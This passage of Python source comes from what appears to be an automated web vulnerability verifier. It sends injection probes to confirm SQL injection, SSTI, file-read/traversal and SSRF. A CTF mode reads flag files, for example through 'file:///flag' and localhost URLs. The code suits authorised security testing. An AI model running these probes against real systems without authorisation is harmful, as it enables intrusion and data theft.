    probe: dict,
    probes_for_attempts=None,
    ev_refs: list[str] | None = None,
    differential: dict | None = None,
    extra_ctx: dict | None = None,
    eval_body: str | None = None,
    commit_body: str | None = None,
    resp_headers_json: str = "",
    title,
    source_tag: str,
    param: str | None = None,
    attempts_out: list[dict] | None = None,
) -> tuple[dict | None, str]:
    """统一执行上下文构造 → 单一真相源证据判定 → pending_attempts 组装 → T3 事务落盘。"""
    rundir = runtime.get("rundir")
    ctx = l2_primitives._build_ctx(
        task,
        actor_id=probe["actor_id"],
        req_method=method,
        req_url=probe["url"],
        req_body=probe["req_body"] or "",
        resp=probe["resp"],
        differential=differential,
        runtime=runtime,
        extra=extra_ctx,
    )
    body_to_check = probe["body"] if eval_body is None else eval_body
    verdict = evidence_assert.assess_evidence(
        assert_kind or attack, body_to_check, probe["req_args_json"], probe["status"], resp_headers_json, context=ctx,
    )
    reason = str(verdict.get("reason") or "")
    if not (verdict.get("passed") and verdict.get("supported")):
        return None, reason

    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    refs = [r for r in (ev_refs if ev_refs is not None else [probe["ref"]]) if r]
    commit_probe = dict(probe, body=commit_body) if commit_body is not None else probe
    att_source = f"deep_verify:{source_tag}"
    pending = []
    for e in (probes_for_attempts or (probe,)):
        is_hit = e is probe
        e_body = commit_probe["body"] if is_hit else e["body"]
        att = mk_att(task, e["method"], e["url"], e["req_body"], e["status"], e_body, is_hit, reason, source=att_source)
        attach_att(
            att,
            ev_ref=(refs[0] if (is_hit and refs) else e["ref"]),
            ev_refs=(refs if is_hit else ([e["ref"]] if e["ref"] else None)),
            log_path=e["log_path"],
            audit_line=e["line"],
        )
        pending.append(att)
    if param:
        _update_wm_clues(rundir, task, params=[param], mode=mode)
    final_title = title(reason) if callable(title) else str(title)
    finding = _commit_t3_finding(
        task,
        attack=attack,
        mode=mode,
        endpoint=endpoint,
        method=method,
        verdict=verdict,
        title=final_title,
        probe=commit_probe,
        ev_refs=refs,
        pending_attempts=pending,
        attempts_out=attempts_out,
        rundir=rundir,
        source_tag=source_tag,
    )
    return finding, reason


def _scrub_sqli_echo(body: str, payload: str) -> str:
    text = str(body or "")
    pl = str(payload or "")
    forms = (
        pl,
        html.escape(pl, quote=True),
        html.escape(pl, quote=False),
        urllib.parse.quote(pl, safe=""),
        urllib.parse.quote_plus(pl),
    )
    for form in forms:
        if form:
            text = text.replace(form, " ")
    text = html.unescape(text)
    if pl:
        text = text.replace(pl, " ")
    return text


def _is_sqli_error_probe(probe: dict) -> bool:
    st = (probe or {}).get("status")
    if isinstance(st, int) and st >= 400:
        return True
    return bool(_SQLI_ERROR_RE.search(str((probe or {}).get("body") or "")))


def _load_confirmed_vector(task: dict, rundir: str | None, *, expected_attack: str) -> dict:
    """读取同任务/工作记忆中已证实的注入通道向量（零外部信任，严格类型过滤）。"""
    out: dict[str, str] = {}
    if rundir and isinstance(task, dict):
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
            if isinstance(wm, dict) and isinstance(wm.get("confirmed_vector"), dict):
                wm_cv = wm["confirmed_vector"]
                if not wm_cv.get("attack") or wm_cv.get("attack") == expected_attack:
                    out.update({k: v for k, v in wm_cv.items() if isinstance(v, str) and v})
        except Exception:                                         # noqa: BLE001
            pass
    if isinstance(task, dict) and isinstance(task.get("_confirmed_vector"), dict):
        t_cv = task["_confirmed_vector"]
        if not t_cv.get("attack") or t_cv.get("attack") == expected_attack:
            out.update({k: v for k, v in t_cv.items() if isinstance(v, str) and v})
    return out


def _record_confirmed_vector(rundir: str | None, task: dict, vec: dict) -> None:
    """将已证实注入通道向量同步写入 task['_confirmed_vector'] 与同族 working_memory。"""
    if not isinstance(task, dict) or not isinstance(vec, dict):
        return
    clean = {k: v for k, v in vec.items() if isinstance(v, str) and v}
    if not clean:
        return
    task["_confirmed_vector"] = dict(clean)
    if clean.get("param"):
        task["_confirmed_param"] = clean["param"]
    if clean.get("separator"):
        task["_confirmed_sep"] = clean["separator"]
    _safe_update_wm(
        rundir,
        task,
        {
            "confirmed_vector": clean,
            **({"known_params": [clean["param"]]} if clean.get("param") else {}),
        },
    )


def _infer_sqli_close_style(payload: str) -> tuple[str, str]:
    s = str(payload or "")
    pref = '"' if '"' in s and ("'" not in s or s.find('"') < s.find("'")) else ("'" if "'" in s else "1")
    suff = "-- -" if "--" in s else ("#" if "#" in s else "")
    return pref, suff


def format_sqli_close_hint(close_prefix, close_suffix="") -> str:
    """将 SQLi 闭合前缀与注释后缀无歧义格式化（避免 repr('1') 误渲染为带单引号的 `'1'`）。"""
    if not isinstance(close_prefix, str):
        return ""
    pref = close_prefix.strip()
    if not pref:
        return ""
    suff = close_suffix.strip() if isinstance(close_suffix, str) else ""
    if pref == "'":
        desc = "单引号字符型(以 ' 闭合)"
    elif pref == '"':
        desc = '双引号字符型(以 " 闭合)'
    elif pref.isdigit():
        desc = f"数字型无引号(基准值 {pref}，勿加单/双引号闭合)"
    else:
        desc = f"前缀 {pref}"
    if suff:
        desc += f"，注释后缀 {suff}"
    return desc


def _verify_sqli(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]

    q_cands, b_cands = _candidate_params(task, "sqli", rundir)
    params = list(q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands)
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    prev_cv = _load_confirmed_vector(task, rundir, expected_attack="sqli")
    confirmed_p = str(task.get("_confirmed_param") or prev_cv.get("param") or "").strip()
    if confirmed_p:
        if confirmed_p in params:
            params.remove(confirmed_p)
        params.insert(0, confirmed_p)
        if skip_safe:
            params = [confirmed_p]
    last_reason = "no_sqli_differential"
    best_safe_finding = None

    for param in params[:4]:
        base = _send_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value="parallax_safe_1", source="deep_verify:sqli", phase="baseline",
        )
        if base is None:
            continue
        _update_wm_clues(rundir, task, body_text=base["body"], mode=mode)

        # 1. 错误型 / 自报型 / 布尔差分（含对称双代数对二元等价类验证，兼容真短假长盲注）
        if not skip_safe:
            for t_val, f_val in _SQLI_DIFF_PAIRS:
                inj = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=t_val, source="deep_verify:sqli", phase="injected",
                )
                if inj is None:
                    continue
                ctrl = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=f_val, source="deep_verify:sqli", phase="control",
                )
                diff_ctx = {
                    "param": param,
                    "same_sibling_fields": True,
                    "baseline": {"status": base["status"], "body": base["body"], "value": "parallax_safe_1"},
                    "injected": {"status": inj["status"], "body": inj["body"], "value": t_val},
                    **({"control": {"status": ctrl["status"], "body": ctrl["body"], "value": f_val}}
                       if ctrl is not None else {}),
                }
                probes_used = [base, inj] + ([ctrl] if ctrl is not None else [])
                refs_used = [inj["ref"], base["ref"], (ctrl or {}).get("ref")]
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=inj, probes_for_attempts=probes_used,
                    ev_refs=refs_used,
                    differential=diff_ctx,
                    title=lambda r, _ep=endpoint, _p=param: f"SQL 注入深度验证确认：{_ep} 参数 {_p}（{r[:60]}）",
                    source_tag="sqli", param=param, attempts_out=attempts_out,
                )
                if (
                    finding is None
                    and ctrl is not None
                    and isinstance(inj.get("status"), int) and 200 <= inj["status"] < 300
                    and isinstance(ctrl.get("status"), int) and 200 <= ctrl["status"] < 300
                    and t_val in _SQLI_SECOND_ALGEBRAIC_PAIR
                ):
                    nt1 = evidence_assert._norm_bool_template(inj["body"], t_val)
                    nf1 = evidence_assert._norm_bool_template(ctrl["body"], f_val)
                    if (nt1 or nf1) and nt1 != nf1:
                        t2_val, f2_val = _SQLI_SECOND_ALGEBRAIC_PAIR[t_val]
                        inj2 = _send_probe(
                            req_fn, audit_fn, rundir, task,
                            method=method, endpoint=endpoint, param=param,
                            value=t2_val, source="deep_verify:sqli", phase="injected2",
                        )
                        ctrl2 = _send_probe(
                            req_fn, audit_fn, rundir, task,
                            method=method, endpoint=endpoint, param=param,
                            value=f2_val, source="deep_verify:sqli", phase="control2",
                        ) if inj2 is not None else None
                        if inj2 is not None and ctrl2 is not None:
                            dual_ctx = dict(
                                diff_ctx,
                                injected2={"status": inj2["status"], "body": inj2["body"], "value": t2_val},
                                control2={"status": ctrl2["status"], "body": ctrl2["body"], "value": f2_val},
                            )
                            finding, reason = _assess_and_commit(
                                task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                                probe=inj,
                                probes_for_attempts=[base, inj, ctrl, inj2, ctrl2],
                                ev_refs=[inj["ref"], ctrl["ref"], inj2["ref"], ctrl2["ref"], base["ref"]],
                                differential=dual_ctx,
                                title=lambda r, _ep=endpoint, _p=param: f"SQL 注入深度验证确认：{_ep} 参数 {_p}（{r[:60]}）",
                                source_tag="sqli_dual_bool", param=param, attempts_out=attempts_out,
                            )
                last_reason = reason or last_reason
                if finding is not None:
                    cpref, csuff = _infer_sqli_close_style(t_val)
                    _record_confirmed_vector(rundir, task, {
                        "attack": "sqli",
                        "param": str(param),
                        "close_prefix": cpref,
                        "close_suffix": csuff,
                        "payload_sample": t_val,
                        "source_ref": str(inj.get("ref") or ""),
                    })
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                    break

        # 1b. 只读元数据/算术拼接与焦点深挖受控时延差分（safe_proof 与 ctf_extract 共用，零业务表读取）
        if not skip_safe and (best_safe_finding is None or mode != "ctf_extract" or not ctf_continue_on_safe_t3()):
            for meta_pl, marker in _SQLI_SAFE_META_PROBES:
                m_probe = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=meta_pl, source="deep_verify:sqli_meta", phase="safe_meta",
                )
                if m_probe is None:
                    continue
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=m_probe, probes_for_attempts=(base, m_probe),
                    ev_refs=[m_probe["ref"], base["ref"]],
                    differential={
                        "marker": marker,
                        "raw_input": f"{m_probe['url']} {meta_pl}",
                        "baseline": {"status": base["status"], "body": base["body"]},
                        "injected": {"status": m_probe["status"], "body": m_probe["body"]},
                    },
                    title=lambda r, _ep=endpoint, _p=param: f"SQL 注入深度验证确认：{_ep} 参数 {_p}（{r[:60]}）",
                    source_tag="sqli_meta", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    cpref, csuff = _infer_sqli_close_style(meta_pl)
                    _record_confirmed_vector(rundir, task, {
                        "attack": "sqli",
                        "param": str(param),
                        "close_prefix": cpref,
                        "close_suffix": csuff,
                        "payload_sample": meta_pl,
                        "source_ref": str(m_probe.get("ref") or ""),
                    })
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                    break

        _time_env = os.environ.get("FX_SQLI_TIME_DIFF", "").strip()
        if (
            not skip_safe
            and best_safe_finding is None
            and _time_env != "0"
            and (_time_env == "1" or task.get("focus_escalation") is True)
        ):
            for t_pl, c_pl in _SQLI_TIME_PROBES:
                t_inj = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=t_pl, source="deep_verify:sqli_time", phase="time_injected",
                )
                if t_inj is None:
                    continue
                t_ctrl = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=c_pl, source="deep_verify:sqli_time", phase="time_control",
                )
                if t_ctrl is None:
                    continue
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=t_inj, probes_for_attempts=(base, t_inj, t_ctrl),
                    ev_refs=[t_inj["ref"], t_ctrl["ref"], base["ref"]],
                    differential={
                        "delay_ms": 2000,
                        "baseline": {"status": base["status"], "body": base["body"], "elapsed_ms": base["elapsed_ms"]},
                        "injected": {"status": t_inj["status"], "body": t_inj["body"], "elapsed_ms": t_inj["elapsed_ms"]},
                        "control": {"status": t_ctrl["status"], "body": t_ctrl["body"], "elapsed_ms": t_ctrl["elapsed_ms"]},
                    },
                    title=f"SQL 时间盲注确认：{endpoint} 参数 {param}",
                    source_tag="sqli_time", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    cpref, csuff = _infer_sqli_close_style(t_pl)
                    _record_confirmed_vector(rundir, task, {
                        "attack": "sqli",
                        "param": str(param),
                        "close_prefix": cpref,
                        "close_suffix": csuff,
                        "payload_sample": t_pl,
                        "source_ref": str(t_inj.get("ref") or ""),
                    })
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                    break

        # 2. 跨端点二阶存储型 SQLi（仅限允许写探针的 POST/PUT/PATCH）
        if (
            best_safe_finding is None
            and not skip_safe
            and method in ("POST", "PUT", "PATCH")
            and second_order_verify_enabled()
            and not _strict_readonly_active(rundir)
            and write_probe_allowed(task, mode)[0]
        ):
            rb0_urls = _resolve_second_order_readback_urls(task, endpoint, base, runtime)
            if rb0_urls:
                p_clean = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value="parallax_clean_2o", source="deep_verify:sqli_second_order", phase="stored_baseline",
                )
                if p_clean is not None:
                    rbc_urls = _resolve_second_order_readback_urls(task, endpoint, p_clean, runtime) or rb0_urls
                    rb0 = _send_readback_get(
                        req_fn, audit_fn, rundir, task, rbc_urls[0],
                        source="deep_verify:sqli_second_order", phase="readback_baseline",
                        paired_write=p_clean,
                    )
                    if (
                        rb0 is not None
                        and isinstance(rb0.get("status"), int)
                        and 200 <= rb0["status"] < 400
                        and not _is_sqli_error_probe(rb0)
                    ):
                        p_q = _send_probe(
                            req_fn, audit_fn, rundir, task,
                            method=method, endpoint=endpoint, param=param,
                            value="parallax'sqli\"", source="deep_verify:sqli_second_order", phase="stored_probe",
                        )
                        if p_q is not None:
                            rbq_urls = _resolve_second_order_readback_urls(task, endpoint, p_q, runtime) or rbc_urls
                            rb_q = _send_readback_get(
                                req_fn, audit_fn, rundir, task, rbq_urls[0],
                                source="deep_verify:sqli_second_order", phase="readback_probe",
                                paired_write=p_q,
                            )
                            if rb_q is not None and _is_sqli_error_probe(rb_q):
                                finding, reason = _assess_and_commit(
                                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                                    probe=rb_q, probes_for_attempts=(p_clean, rb0, p_q, rb_q),
                                    ev_refs=[rb_q["ref"], p_q["ref"], rb0["ref"], p_clean["ref"]],
                                    title=f"二阶存储型 SQL 注入确认：{endpoint} → {rb_q['url']} 参数 {param}",
                                    source_tag="sqli_second_order", param=param, attempts_out=attempts_out,
                                )
                                last_reason = reason or last_reason
                                if finding is not None:
                                    if _is_goal_satisfied(finding, mode):
                                        return finding
                                    best_safe_finding = best_safe_finding or finding

        # 3. 仅 ctf_extract 档位委托 ctf_extract 模块执行夺旗读取探测
        if mode == "ctf_extract":
            union_finding = ctf_extract.sqli_union_extract(
                task, runtime, mode,
                endpoint=endpoint, method=method, param=param,
                base_probe=base, attempts_out=attempts_out,
                send_probe_fn=_send_probe,
                assess_and_commit_fn=_assess_and_commit,
                load_confirmed_vector_fn=_load_confirmed_vector,
                is_sqli_error_fn=_is_sqli_error_probe,
                scrub_sqli_echo_fn=_scrub_sqli_echo,
            )
            if union_finding is not None:
                if _is_goal_satisfied(union_finding, mode):
                    return union_finding
                best_safe_finding = best_safe_finding or union_finding

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="sqli", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _verify_ssti(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]

    q_cands, b_cands = _candidate_params(task, "ssti", rundir)
    params = q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    confirmed_p = str(task.get("_confirmed_param") or "").strip()
    if skip_safe and confirmed_p and confirmed_p in params:
        params = [confirmed_p]
    last_reason = "no_ssti_eval"
    best_safe_finding = None

    for param in params[:4]:
        for pair_idx, (lit_val, expr1, expr2, exp1, exp2, fam) in enumerate(() if skip_safe else _SSTI_ARITH_PAIRS):
            _do_2o = (
                pair_idx < 2
                and best_safe_finding is None
                and method in ("POST", "PUT", "PATCH")
                and second_order_verify_enabled()
                and not _strict_readonly_active(rundir)
                and write_probe_allowed(task, mode)[0]
            )
            p0 = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=lit_val, source="deep_verify:ssti", phase="baseline",
            )
            if p0 is None:
                continue
            rb0_urls = _resolve_second_order_readback_urls(task, endpoint, p0, runtime) if _do_2o else []
            rb0 = (
                _send_readback_get(req_fn, audit_fn, rundir, task, rb0_urls[0], source="deep_verify:ssti_second_order", phase="readback_base", paired_write=p0)
                if rb0_urls else None
            )
            p1 = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=expr1, source="deep_verify:ssti", phase="probe1",
            )
            if p1 is None:
                continue
            rb1_urls = (_resolve_second_order_readback_urls(task, endpoint, p1, runtime) or rb0_urls) if rb0_urls else []
            rb1 = (
                _send_readback_get(req_fn, audit_fn, rundir, task, rb1_urls[0], source="deep_verify:ssti_second_order", phase="readback_1", paired_write=p1)
                if rb1_urls else None
            )
            p2 = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=expr2, source="deep_verify:ssti", phase="probe2",
            )
            if p2 is None:
                continue
            rb2_urls = (_resolve_second_order_readback_urls(task, endpoint, p2, runtime) or rb0_urls) if rb0_urls else []
            rb2 = (
                _send_readback_get(req_fn, audit_fn, rundir, task, rb2_urls[0], source="deep_verify:ssti_second_order", phase="readback_2", paired_write=p2)
                if rb2_urls else None
            )
            b0, b1, b2 = p0["body"], p1["body"], p2["body"]
            if (
                200 <= (p0["status"] or 0) < 300
                and 200 <= (p1["status"] or 0) < 300
                and 200 <= (p2["status"] or 0) < 300
                and not re.search(rf"\b{exp1}\b", b0)
                and re.search(rf"\b{exp1}\b", b1) and "{{" not in b1 and "${" not in b1
                and re.search(rf"\b{exp2}\b", b2) and "{{" not in b2 and "${" not in b2
            ):
                finding, reason = _assess_and_commit(
                    task, runtime, attack="ssti", mode=mode, endpoint=endpoint, method=method,
                    probe=p2, probes_for_attempts=(p0, p1, p2),
                    ev_refs=[p2["ref"], p1["ref"], p0["ref"]],
                    differential={
                        "baseline": {"status": p0["status"], "body": b0},
                        "injected": {"status": p1["status"], "body": b1},
                        "control": {"status": p2["status"], "body": b2},
                    },
                    title=f"SSTI 算术求值确认（{fam}）：{endpoint} 参数 {param}",
                    source_tag="ssti", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                    break

            if rb0 and rb1 and rb2:
                r0, r1, r2 = rb0["body"], rb1["body"], rb2["body"]
                if (
                    200 <= (rb0["status"] or 0) < 300
                    and 200 <= (rb1["status"] or 0) < 300
                    and 200 <= (rb2["status"] or 0) < 300
                    and not re.search(rf"\b{exp1}\b", r0)
                    and re.search(rf"\b{exp1}\b", r1) and "{{" not in r1 and "${" not in r1
                    and re.search(rf"\b{exp2}\b", r2) and "{{" not in r2 and "${" not in r2
                ):
                    finding, reason = _assess_and_commit(
                        task, runtime, attack="ssti", mode=mode, endpoint=endpoint, method=method,
                        probe=rb2, probes_for_attempts=(p0, rb0, p1, rb1, p2, rb2),
                        ev_refs=[rb2["ref"], p2["ref"], rb1["ref"], p1["ref"], rb0["ref"], p0["ref"]],
                        differential={
                            "baseline": {"status": rb0["status"], "body": r0},
                            "injected": {"status": rb1["status"], "body": r1},
                            "control": {"status": rb2["status"], "body": r2},
                        },
                        title=f"二阶存储型 SSTI 确认（{fam}）：{endpoint} → {rb2['url']} 参数 {param}",
                        source_tag="ssti_second_order", param=param, attempts_out=attempts_out,
                    )
                    last_reason = reason or last_reason
                    if finding is not None:
                        if _is_goal_satisfied(finding, mode):
                            return finding
                        best_safe_finding = best_safe_finding or finding
                        break

        if mode == "ctf_extract":
            best_safe_finding, satisfied = ctf_extract.ssti_ctf_extract(
                task, runtime, mode,
                endpoint=endpoint, method=method, param=param,
                best_safe_finding=best_safe_finding, attempts_out=attempts_out,
                send_probe_fn=_send_probe,
                update_wm_clues_fn=_update_wm_clues,
                assess_and_commit_fn=_assess_and_commit,
                is_goal_satisfied_fn=_is_goal_satisfied,
            )
            if satisfied:
                return best_safe_finding

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="ssti", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _verify_lfi(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    attack = str(task.get("attack") or "lfi").strip().lower()
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]

    q_cands, b_cands = _candidate_params(task, attack, rundir)
    params = q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    payloads = [] if skip_safe else list(_LFI_SAFE_PAYLOADS)
    if mode == "ctf_extract":
        payloads += ctf_extract.lfi_ctf_payloads(task, rundir)
    last_reason = "no_file_signature"
    best_safe_finding = None

    for param in params[:4]:
        queue = [(pl, 0) for pl in payloads]
        seen_values = set()
        queued_values = set(payloads)
        followups = 0
        while queue:
            pl, depth = queue.pop(0)
            if pl in seen_values:
                continue
            seen_values.add(pl)
            probe = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=pl, source=f"deep_verify:{attack}", phase=mode,
            )
            if probe is None:
                continue
            clue_paths = _update_wm_clues(rundir, task, body_text=probe["body"], mode=mode)
            decoded_chunks = _decode_b64_printable_chunks(probe["body"]) if "base64-encode" in pl else []
            eval_body = (
                (probe["body"] + "\n[base64_decoded]\n" + "\n".join(decoded_chunks))[:4096]
                if decoded_chunks else probe["body"]
            )
            finding, reason = _assess_and_commit(
                task, runtime, attack=attack, assert_kind="file_read", mode=mode,
                endpoint=endpoint, method=method, probe=probe,
                eval_body=eval_body, commit_body=(eval_body if decoded_chunks else None),
                title=f"任意文件读取/路径穿越确认：{endpoint} 参数 {param}",
                source_tag=attack, param=param, attempts_out=attempts_out,
            )
            last_reason = reason or last_reason
            if finding is not None:
                if _is_goal_satisfied(finding, mode):
                    return finding
                best_safe_finding = best_safe_finding or finding
            if mode == "ctf_extract" and depth == 0 and followups < 4:
                followups = ctf_extract.lfi_enqueue_ctf_followups(
                    pl, clue_paths,
                    seen_values=seen_values,
                    queued_values=queued_values,
                    queue=queue,
                    followups=followups,
                    max_followups=4,
                )

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _verify_ssrf(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    listener = runtime.get("oob_listener")

    q_cands, b_cands = _candidate_params(task, "ssrf", rundir)
    params = q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands
    last_reason = "no_ssrf_confirmation"
    best_safe_finding = None

    if listener is not None:
        cb_host, cb_port = listener.endpoint_info()
        if (cb_host and cb_port) or (hasattr(listener, "is_available") and listener.is_available()):
            for param in params[:4]:
                tok_meta = listener.issue_token(str(task["task_id"]), kind="ssrf")
                cb_url = tok_meta["callback_url"]
                cb_cands = [cb_url]
                if (
                    os.environ.get("FX_OOB_CONTAINER_BRIDGE", "1").strip() != "0"
                    and (urllib.parse.urlsplit(endpoint).hostname or "").lower() in ("127.0.0.1", "localhost", "::1")
                    and isinstance(tok_meta.get("alt_callback_urls"), list)
                    and tok_meta["alt_callback_urls"]
                ):
                    cb_cands.append(tok_meta["alt_callback_urls"][0])
                _safe_update_wm(
                    rundir, task,
                    {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": False, "hit_count": 0}]},
                )
                probe = None
                hits = []
                for _cb_try in cb_cands[:2]:
                    probe = _send_probe(
                        req_fn, audit_fn, rundir, task,
                        method=method, endpoint=endpoint, param=param,
                        value=_cb_try, source="deep_verify:ssrf", phase="oob_probe",
                    )
                    if probe is None:
                        continue
                    if hasattr(listener, "record_probe_context"):
                        listener.record_probe_context(tok_meta["token"], {
                            "task_id": str(task["task_id"]),
                            "attack": "ssrf",
                            "endpoint": endpoint,
                            "method": method,
                            "param": param,
                            "probe_ref": probe.get("ref") or "",
                            "request": dict(probe.get("req_args") or {"method": method, "url": endpoint}),
                            "source": "deep_verify:ssrf_oob",
                        })
                    hits = listener.poll_hits(tok_meta["token"], task_id=str(task["task_id"]), wait_sec=0.5)
                    if hits:
                        break
                if probe is None:
                    continue
                if hits:
                    oob_ref = str(hits[0].get("evidence_ref") or "").strip()
                    if not oob_ref:
                        continue
                    if hasattr(listener, "mark_token_claimed"):
                        listener.mark_token_claimed(tok_meta["token"])
                    _safe_update_wm(
                        rundir, task,
                        {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": True, "hit_count": len(hits)}]},
                    )
                    oob_obs = {
                        "hit": True,
                        "hit_count": len(hits),
                        "token": tok_meta["token"],
                        "task_id": str(task["task_id"]),
                        "evidence_ref": oob_ref,
                    }
                    rh_json = json.dumps({"status": probe["status"], "content_type": probe["content_type"]}, ensure_ascii=False)
                    finding, reason = _assess_and_commit(
                        task, runtime, attack="ssrf", mode=mode, endpoint=endpoint, method=method,
                        probe=probe, ev_refs=[oob_ref, probe["ref"]],
                        extra_ctx={"oob_observation": oob_obs}, resp_headers_json=rh_json,
                        title=f"SSRF 带外回调确认：{endpoint} 参数 {param}",
                        source_tag="ssrf_oob", param=param, attempts_out=attempts_out,
                    )
                    last_reason = reason or last_reason
                    if finding is not None:
                        if _is_goal_satisfied(finding, mode):
                            return finding
                        best_safe_finding = best_safe_finding or finding

    if mode == "ctf_extract":
        for param in params[:3]:
            for target_val in ("http://127.0.0.1/flag", "http://localhost/flag", "file:///flag"):
                probe = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=target_val, source="deep_verify:ssrf_ctf", phase="ctf_extract",
                )
                if probe is None:
                    continue
                finding, _ = _assess_and_commit(
                    task, runtime, attack="ssrf", mode=mode, endpoint=endpoint, method=method,
                    probe=probe, title=f"SSRF（CTF 提取）：{endpoint} 参数 {param}",
                    source_tag="ssrf_ctf", attempts_out=attempts_out,
                )
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="ssrf", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _send_raw_probe(
    req_fn, audit_fn, rundir, task, *,
    method: str, endpoint: str, data=None, headers=None, files=None,
    audit_body: str = "", source: str, phase: str,
):
    req_method = str(method or "POST").upper()
    t0 = time.monotonic()
    req_args = {"method": req_method, "url": endpoint}
    if headers:
        req_args["headers"] = dict(headers)
    if audit_body:
        req_args["body"] = audit_body
    if files is not None and isinstance(files, dict):
        req_args["files"] = sorted(str(k) for k in files.keys())
    kwargs = {"timeout": 10, "allow_redirects": False}
    if data is not None:
        kwargs["data"] = data
    if headers:
        kwargs["headers"] = dict(headers)
    if files is not None:
        kwargs["files"] = files
    try:
        resp = req_fn(req_method, endpoint, **kwargs)
    except Exception:                                             # noqa: BLE001
        return None
    if resp is None:
        return None
    elapsed_ms = round(max(0.0, (time.monotonic() - t0) * 1000.0), 2)
    body = getattr(resp, "text", None) or ""
    status = getattr(resp, "status_code", None)
    actor_id = getattr(resp, "identity_used", None) or "anonymous"
    hdrs = l2_primitives._lower_headers(getattr(resp, "headers", None))
    ctype = hdrs.get("content-type", "")
    ref, ln, lp = audit_fn(
        rundir, method=req_method, url=endpoint,
        request_body=audit_body, status=status, body=body,
        identity=actor_id, source=source, extra={"phase": phase},
    )
    return {
        "resp": resp,
        "status": status,
        "body": body,
        "content_type": ctype,
        "url": endpoint,
        "method": req_method,
        "param": "",
        "value": audit_body,
        "req_body": audit_body or None,
        "req_args_json": json.dumps(req_args, ensure_ascii=False),
        "req_args": req_args,
        "actor_id": actor_id,
        "elapsed_ms": elapsed_ms,
        "ref": ref or "",
        "line": ln,
        "log_path": lp or "",
    }


def _xxe_transports(task: dict) -> list[tuple[str, str | None]]:
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(
        task.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").lower()
    file_fields = contracts.sanitize_param_names(rc.get("file_fields") or ())
    has_files = bool(file_fields) or rc.get("has_file_input") is True
    if "multipart" in ct or has_files:
        fields = file_fields or ["file"]
